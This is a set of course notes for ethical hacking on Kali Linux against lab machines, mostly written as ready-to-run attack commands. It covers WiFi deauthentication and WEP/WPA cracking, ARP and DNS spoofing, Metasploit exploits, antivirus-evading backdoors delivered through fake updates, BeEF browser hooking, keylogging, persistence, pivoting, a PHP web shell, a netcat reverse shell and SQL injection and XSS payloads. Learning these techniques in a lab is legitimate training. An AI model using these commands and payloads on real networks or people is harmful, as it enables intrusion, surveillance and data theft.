# Ethical Hacking From Scratch

**Notes for the Ethical Hacking from Scratch Course.**

**Kali Linux was used for this course.**

## Topics:

1. [Network Hacking](#Network-Hacking)

1. [Gaining Access](#Gaining-Access)

1. [Post Exploitation](#Post-Exploitation)

1. [Website Hacking](#Website-Hacking)

<br>

## Network Hacking

* To list all network interfaces available, we can use `ifconfig`. The MAC address can be viewed under _ether_ in _wlan0_ and the IP can be viewed under _inet_ in _eth0_.

* To change the MAC address:

```shell
ifconfig wlan0 down #disables wlan0

ifconfig wlan0 hw ether 00:11:22:33:44:55 #sets hardware address of wlan0

ifconfig wlan0 up #enables wlan0
```

* To list only wireless interfaces, we can use `iwconfig`.

* To change _wlan0_ to monitor mode:

```shell
ifconfig wlan0 down

airmon-ng check kill #optional; kills any process that disturb interface in monitor mode

iwconfig wlan0 mode monitor #changes wlan0 mode to monitor

ifconfig wlan0 up
```

---

* To sniff packets, we can use _airodump-ng_:

```shell
airodump-ng wlan0 #here, wlan0 must be in monitor mode in order to fetch details
```

* To sniff packets on particular wifi bands:

```shell
airodump-ng --band a wlan0 #captures all networks with 5 GHz band

airodump-ng --band abg wlan0 #captures 2.5 GHz and 5 GHz networks at the same time
```

* To do targeted packet sniffing:

```shell
airodump-ng --bssid 54:37:BB:B5:BB:09 --channel 4 --write testfile wlan0 #captures a particular network with given bssid and channel number, then it saves data to a file called testfile
#this will also show the devices connected to network
```

* To run a deauthentication attack, which can disconnect any client from any network:

```shell
aireplay-ng --deauth 100000000 -a 54:37:BB:B5:BB:09 -c 70:BB:E9:7B:AE:D2 wlan0
#here, aireplay-ng is the program name, followed by the deauth attack specifications including the MAC address of target router (-a) and MAC address of target client (-c)
```

---

* WEP(Wired Equivalent Privacy) can be cracked using two tools: _airodump-ng_ and _aircrack-ng_.

* To crack into a busy WEP network:

```shell
airodump-ng --bssid 54:37:BB:B5:BB:09 --channel 4 --write wep_test wlan0
#capturing data packets from WEP network and writing it into a file

aircrack-ng wep_test-01.cap
#analyze captured data, cracks the key and prints it
```

* To crack into a non-busy WEP network, we need to do a fake authentication attack:

```shell
airodump-ng --bssid 54:37:BB:B5:BB:09 --channel 11 --write arpreplay wlan0

aireplay-ng --fakeauth 0 -a 70:BB:E9:7B:AE:D2 -h 1A:AB:2E:49:AA:AD wlan0
#to associate with network; uses aireplay-ng tool to run a fake authentication attack on given MAC address access point (-a) and by wireless adapter having monitor mode(-h).

aireplay-ng --arpreplay -b 70:BB:E9:7B:AE:D2 -h 1A:AB:2E:49:AA:AD wlan0
#ARP request replay; forces access point to generate new IVs

aircrack-ng arpreplay-01.cap
```

---

* To crack WPA/WPA2:

```shell
airodump-ng --bssid 54:37:BB:B5:BB:09 --channel 3 --write wpa-handshake wlan0
#capture handshake (when client joins network)
#deauth attack can be done in parallel to capture handshake
aireplay-ng --deauth 4 -a 54:37:BB:B5:BB:09 -c 70:BB:E9:7B:AE:D2 wlan0
#After this handshake is captured and stored in file

crunch 6 8 ria258 -o trial-wordlist.txt
#wordlist created using crunch with specifics

aircrack-ng wpa-handshake-01.cap -w trial-wordlist.txt
```

---

* For devices connected on same network:

```shell
netdiscover -r 10.0.2.1/24 #search devices on same subnet as Kali

netdiscover -c 10 -r 10.0.2.1/24 -i eth0 #increases no. of packets
```

* zenmap (GUI for nmap) can be used to gather more data about devices within subnet range.

---

* ARP Spoofing using arpspoof:

```shell
arp -a #to view arp table, works on both Linux and Windows

arpspoof -i eth0 -t 10.0.2.15 10.0.2.1 #arpspoof target victim (Windows VM) through gateway

arpspoof -i eth0 -t 10.0.2.1 10.0.2.15 #arpspoof target router (gateway) through victim
#both arpspoof commands required to be run simultaneously
#result can be observed by viewing changed MAC address using 'arp -a' on victim PC

echo 1 > /proc/sys/net/ipv4/ip_forward #enable port forwarding
```

* ARP Spoofing using Bettercap:

```shell
bettercap -iface eth0 #initialize

net.probe on #net probing, gives list of connected IPs

net.show #list of connected clients
#'help' can be used to view modules

set arp.spoof.fullduplex true
set arp.spoof.targets 10.0.2.15 #change parameter values

arp.spoof on #start arp spoofer

net.sniff on #sniff packets

#.cap files can be created to run custom scripts to save time
bettercap -iface eth0 -caplet spoof.cap
```

* HTTPS and HSTS can be bypasses using caplets from Bettercap, such as hstshijack.

* DNS Spoofing:

```shell
service apache2 start #start web server

bettercap -iface eth0 -caplet spoof.cap

set dns.spoof.all true

set dns.spoof.domains zsecurity.org, *.zsecurity.org

dns.spoof on
#by default, it will redirect to interface address (10.0.2.4)
```

* Wireshark can be used to analyze packets sniffed using MITM attacks.

---

<br>

## Gaining Access

Three main approaches:

1. [Server Side](#server-side)

2. [Client Side](#client-side)

3. [Social Engineering](#social-engineering)

### Server Side

---

* To check if the Metasploitable machine and the Kali machine are on the same network, we can do a ping test:

```shell
ping 10.0.2.5
```

* zenmap can be used to gather more information about the server, as we have the IP now. Based on the vulnerable ports and services, we can discover more attacks on it.

* For each open port or service, we can Google them followed by the term 'exploit', and that will give us an idea about the vulnerabilities.

* Metasploit framework can be used to develop and launch exploits.

* Example of backdoor vulnerability:

```shell
msfconsole #launches Metasploit

use exploit/unix/ftp/vsftpd_234_backdoor #use particular exploit

show options

set RHOSTS 10.0.2.5

exploit #launch exploit
```

* Example of payload execution:

```shell
msfconsole

use exploit exploit/multi/samba/usermap_script

show options

set RHOSTS 10.0.2.5

show payloads #shows all possible payloads for particular exploit

#bind payloads open up a port on the target computer, and we can connect to it
#reverse payloads open up a port on our machine, and the target computer can connect to it
#reverse payloads can bypass firewalls

set PAYLOAD cmd/unix/reverse_netcat #sets payload

show options

set LHOST 10.0.2.4

exploit
```

### Client Side

---

* These attacks require user interaction and should be attempted if server-side attacks do not work.

* We can use Veil framework to generate backdoors which cannot be detected by anti-virus softwares.

```shell
veil

use 1 #uses evasion

list #shows list of payloads

use 15 #uses particular payload

set LHOST 10.0.2.7 #value as our IP

set LPORT 8080

set PROCESSORS 1 #making the payload unique by setting properties values

set SLEEP 5

generate #generate the backdoor
```

* Once backdoor is generated, we can check if it is detected by antivirus programs.

* To listen for incoming connections:

```shell
msfconsole

use exploit/multi/handler #module for listening incoming connections

show options

set PAYLOAD windows/meterpreter/reverse_https #set payload option

set LHOST 10.0.2.7 #set lhost as ip address

set LPORT 8080

exploit
```

* To check if backdoor works, we first need to move the backdoor file to the location '/var/www/html'.Then, after starting the Kali web server, we can use the Windows VM to visit the specific directory of the backdoor file.

* We can use EvilGrade to launch a fake upgrade in order to make the target download the backdoor:

```shell
cd /opt/evilgrade

./evilgrade

show modules

configure dap #this selects the module 'dap'

show options

set agent /var/www/html/evil-files/rev_https_8080.exe #path of backdoor file

set endsite www.speedbit.com

start

#Now we would want to be the MITM, so in a separate terminal we can use spoof.cap and DNS spoofing; note that metasploit is still listening for incoming connections in the background

bettercap -iface eth0 -caplet spoof.cap

set dns.spoof.all true

set dns.spoof.domains update.speedbit.com

dns.spoof on

#Now we can check the software(DAP) for updates on the Windows machine, and get access to it remotely
```

* Another method for downloading backdoors is using a software called BDFProxy:

```shell
#Navigate to /opt/BDFProxy, and configure bdfproxy.cfg according to target

cd /opt/BDFProxy/

./bdf_proxy.py

#Now, become the MITM
bettercap -iface eth0 -caplet spoof.cap

#Apply a rule for packets
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080

#run resource file given by BDFProxy
msfconsole --resource /opt/BDFProxy/bdfproxy_msf_resource.rc

#Now, we can wait for target computer to download something like an .exe file, so that it can get backdoored during the process
```

### Social Engineering

---

* These attacks rely on gathering info about the user, and building a strategy based on the info gathered.

* Maltego can be used as an information gathering tool. Based on the info gathered, strategies can be built for the target.

* We can combine backdoor with any file by using a [download-and-execute payload](../autoit-download-and-execute.txt). As this sample script is written in AutoIt, we have to change extension from .txt to .au3. Then, it can be compiled into a .exe file, and moved to the directory /var/www/html/. At the same time, we have to listen for incoming connections using Metasploit.

* Using a right-to-left override character, we can spoof the file extension (from .exe to .jpg, for example).

* Email spoofing can be done by using a SMTP server, or using PHP mail functions coupled with a web hosting plan.

* BeEF (Browser Exploitation Framework) can be used to launch attacks on a hooked target. A basic way of hooking a browser is by injecting the given script into the web file of Kali and visiting the IP address on target machine.

* Script for injecting BeEF:

```javascript
var imported = document.createElement('script');
imported.src = 'http://10.0.2.7:3000/hook.js';
document.head.appendChild(imported);
```

* By using BeEF with Bettercap, we can inject JavaScript code into the target browser.

```shell
#first add BeEF injection script file location into hstshijack.cap payload section

bettercap -iface eth0 -caplet spoof.cap

hstshijack/hstshijack

#if target computer loads any website on the browser now, it gets hooked to BeEF
```

* Once hooked, we can use BeEF commands to attack the target.

* Using BeEF, we can also hook a machine that exists outside our network. We have to use our external IP address whenever we're sending it out of our network (in the BeEF injecting script, for example); and we've to configure our router such that it redirects the port that we're listening on to the internal IP address of the Kali machine (port forwarding).

---

<br>

## Post Exploitation

* Assuming that one already has access to the target computer through Metasploit, we can run multiple commands on Meterpreter:

```shell
#inside meterpreter session currently

help #shows help manual

background #backgrounds current session

sessions -l #lists all current sessions

sessions -i 4 #to interact with particular session

sysinfo #shows info about target computer

ipconfig #shows all interfaces connected to target computer

ps #shows all running processes

migrate 4376 #migrates meterpreter from current PID (backdoor) to new PID (e.g. - explorer.exe)

pwd #get current working directory

ls #list all files and directories

#cd can be used to switch directories

cat test.txt #read contents of file

download test.txt #download file

upload car-image.exe #upload file

execute -f car-image.exe #execute file

shell #opens Windows Shell to run Windows commands
```

* Using metasploit and veil-evasion together is proven to be more robust and undetectable:

```shell
#inside metasploit currently

use exploit/windows/local/persistence #to use persistence module

show options

set EXE_NAME browser.exe

set SESSION 4

show advanced #advanced options

set EXE::Custom /var/www/html/evil-files/rev_https_8080.exe

exploit

#the resource file given can be used to clean up, if you do not want to run the backdoor file anymore

sessions -K #kills all sessions

use exploit/multi/handler #listen for incoming connections

show options

exploit #this will work now even if target computer is restarted, because the backdoor has been injected into it
```

* Spying on target computer:

```shell
#inside meterpreter session currently

keyscan_start #start module to capture keystrokes

keyscan_dump #shows log of keystrokes

keyscan_stop #stop sniffer

screenshot #takes a snap
```

* Pivoting can be used as a technique to use the device that we hacked, in order to hack more devices that only this device has access to:

```shell
#inside Metasploit currently, with a Windows machine hacked

background #background current Windows session

use post/multi/manage/autoroute #autoroute module for pivoting

show options

set SESSION 1 #Windows session ID is 1

set SUBNET 10.20.15.0 #subnet for Metasploitable machine, which is connected to Windows but not Kali

exploit #creates route

use exploit exploit/multi/samba/usermap_script #exploit for Metasploitable

show options

set RHOSTS 10.0.2.5

show payloads

set PAYLOAD cmd/unix/bind_netcat

exploit #to access Metasploitable
```

---

<br>

## Website Hacking

1. [Information Gathering](#information-gathering)

2. [File Vulnerabilities](#file-vulnerabilities)

3. [SQL Injection Vulnerabilities](#sql-injection-vulnerabilities)

4. [Cross Site Scripting Vulnerabilities](#cross-site-scripting-vulnerabilities)

5. [Discovering Vulnerabilities Automatically](#discovering-vulnerabilities-automatically)

For this section, the Metasploitable machine can be used with Kali, as we'll be making use of the web files stored in the former and attack it on using the latter. We can visit the Metasploitable website by simply using the IP address of the machine.

### Information Gathering

---

* [Whois Lookup](https://whois.domaintools.com/) can be used to find info about owner of target.

* [Netcraft](https://sitereport.netcraft.com/) shows the technologies used on the target.

* [Robtex](https://www.robtex.com/) shows comprehensive info about target.

* If we cannot hack our target website, we can hack other websites on the same server, to gain target access. To find websites on the same server, use Robtex DNS lookup (names pointing to same IP address).

* Knock can be used to find subdomains of target website:

```shell
knockpy google.com #shows subdomains of google.com
```

* Dirb can be used to find files & directories in target website:

```shell
man dirb #info about dirb

dirb http://10.0.2.5/mutillidae #uses default wordlist file to check directories

#this will give a list of discovered files for more info
```

### File Vulnerabilities

---

* File upload vulnerabilities allow users to upload executable files.

* Weevely can be used to generate PHP shells (backdoors) and gain access:

```shell
weevely generate 1234 /root/shell.php #generates a php shell with the password '1234'

#now the shell can be uploaded in the target website
#weevely can be used to interact with the uploaded file
#we have to give url of uploaded file and password

weevely http://10.0.2.5/dvwa/hackable/uploads/shell.php 1234 #this will give access to target file system
```

* Code execution vulnerabilities allow us to execute OS code on target server.

* Netcat can be used for this as it listens and connects computers:

```shell
nc -vv -l -p 8080 #using netcat to listen on port 8080

#now, we can try to connect from target server to our computer using the code execution vulnerability
nc -e /bin/sh 10.0.2.7 8080 #this command to be entered in the website
```

* Local file inclusion vulnerabilities allow us to read files on the same server. This can be exposed through the URL. For example, the URL can be manipulated to view the files in the directory /etc/passwd.

* Remote file inclusion vulnerabilities allow us to read files from any server. This can be done by uploading PHP shells and payloads.

### SQL Injection Vulnerabilities

---

* SQL Injection vulnerabilities can give complete access to the databases and other files. To try and discover SQL injections, we need to browse through the target and try to break each page.

* SQLi examples:

    1. ' - this can be used to break the page
    2. a' or 1=1# - the first part contains a quote to end the query, the second part is always true so it gets executed, pound sign is used to comment any query following this
    3. username' #

* SQLi can be done by manipulating the URL as well (if URL contains parameters such as = or ?, for example). Note that we have to encode special characters in URL; like converting # to %23.

* SQLMap is a tool used to exploit SQLi:

```shell
sqlmap -u "http://10.0.2.5/mutillidae/index.php?page=user-info.php&username=admin&password=passd&user-info-php-submit-button=View+Account+Details"

sqlmap --help

sqlmap -u "http://10.0.2.5/mutillidae/index.php?page=user-info.php&username=admin&password=passd&user-info-php-submit-button=View+Account+Details" --tables -D owasp10 #this will show the tables from the database 'owasp10'
```

* To prevent SQLi, one must use parameterized statements, by separating data from code.

### Cross Site Scripting Vulnerabilities

---

* XSS vulnerabilities allow us to inject JS code into the page, executed when the page loads.

* Reflected XSS are non-persistent and not stored in the website. It works only if target visits a specific URL.

* Similar to SQLi, XSS attacks can be done easily if URL contains specific parameters, or if there are text boxes in the website. For example, entering ```<script>alert("XSS")</script>``` in a text box will result in website prompting "XSS" due to the vulnerability.

* Stored XSS is persistent on the page, executed everytime it's loaded. Similar XSS attacks can be done to achieve the intended effect.

* BeEF can be used too to hook a URL and inject it into the stored XSS page. So, anyone who visits that page will be hooked to BeEF.

* To hook to BeEF, we have to simply insert the hook script with our IP into the textbox in the target website. With stored XSS attacks, anyone who visits that page will be hooked to BeEF.

* To prevent XSS vulnerabilities, minimise usage of user input in HTML and filter the input before inserting into page.

### Discovering Vulnerabilities Automatically

---

* ZAP (Zed Attack Proxy) tool is used to automatically find vulnerabilities in web apps.

* While pentesting a particular website, we have to try all vulnerabilities with the parameters of each subdomain.

* Pentest reports are documents that include all of our findings for the client to understand.
